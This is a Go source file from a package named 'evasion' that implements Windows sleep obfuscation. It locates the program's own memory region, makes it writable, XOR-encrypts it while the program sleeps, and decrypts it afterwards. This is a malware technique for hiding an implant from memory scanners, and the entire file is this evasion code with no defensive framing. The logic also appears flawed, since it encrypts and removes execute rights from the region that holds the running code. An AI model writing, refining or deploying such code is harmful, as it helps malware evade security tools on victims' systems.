package evasion


import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"time"
	"unsafe"

	"log"

	"golang.org/x/sys/windows"
)

var (
	sleepObfuscationEnabled = false
	xorKey                  [32]byte
)

func EnableSleepObfuscation() {
	if _, err := rand.Read(xorKey[:]); err != nil {
		binary.LittleEndian.PutUint64(xorKey[0:], 0xDEADBEEFCAFEBABE)
		binary.LittleEndian.PutUint64(xorKey[8:], 0x0102030405060708)
		binary.LittleEndian.PutUint64(xorKey[16:], 0xFEDCBA9876543210)
		binary.LittleEndian.PutUint64(xorKey[24:], 0xA5A5A5A5A5A5A5A5)
	}
	sleepObfuscationEnabled = true
	log.Println("[evasion] Sleep obfuscation enabled")
}

func ObfuscatedSleep(ms uint32) {
	if !sleepObfuscationEnabled {
		time.Sleep(time.Duration(ms) * time.Millisecond)
		return
	}

	base, size, err := getCurrentModuleRegion()
	if err != nil {
		log.Printf("[evasion] Failed to get module region: %v, falling back to normal sleep\n", err)
		time.Sleep(time.Duration(ms) * time.Millisecond)
		return
	}

	log.Printf("[evasion] Encrypting memory region 0x%x (%d bytes) before sleep\n", base, size)

	var oldProtect uint32
	if err := windows.VirtualProtect(base, size, windows.PAGE_READWRITE, &oldProtect); err != nil {
		log.Printf("[evasion] VirtualProtect failed: %v\n", err)
		time.Sleep(time.Duration(ms) * time.Millisecond)
		return
	}

	xorMemory(base, size)

	time.Sleep(time.Duration(ms) * time.Millisecond)

	xorMemory(base, size)

	windows.VirtualProtect(base, size, oldProtect, &oldProtect)

	log.Println("[evasion] Memory decrypted, resuming")
}

func xorMemory(base uintptr, size uintptr) {
	mem := unsafe.Slice((*byte)(unsafe.Pointer(base)), size)
	keyLen := len(xorKey)
	for i := range mem {
		mem[i] ^= xorKey[i%keyLen]
	}
}

func getCurrentModuleRegion() (uintptr, uintptr, error) {
	funcPtr := windows.NewCallback(func() uintptr { return 0 })

	var mbi windows.MemoryBasicInformation
	size := unsafe.Sizeof(mbi)

	ret, _, err := windows.NewLazySystemDLL("kernel32.dll").
		NewProc("VirtualQuery").
		Call(funcPtr, uintptr(unsafe.Pointer(&mbi)), size)

	if ret == 0 {
		return 0, 0, fmt.Errorf("VirtualQuery failed: %w", err)
	}

	base := mbi.AllocationBase
	totalSize := uintptr(0)

	addr := base
	for {
		ret, _, _ = windows.NewLazySystemDLL("kernel32.dll").
			NewProc("VirtualQuery").
			Call(addr, uintptr(unsafe.Pointer(&mbi)), size)
		if ret == 0 {
			break
		}
		if mbi.AllocationBase != base {
			break
		}
		if mbi.State != windows.MEM_COMMIT {
			addr += uintptr(mbi.RegionSize)
			continue
		}
		totalSize += uintptr(mbi.RegionSize)
		addr += uintptr(mbi.RegionSize)
	}

	if totalSize == 0 {
		return 0, 0, fmt.Errorf("could not determine module size")
	}

	return base, totalSize, nil
}
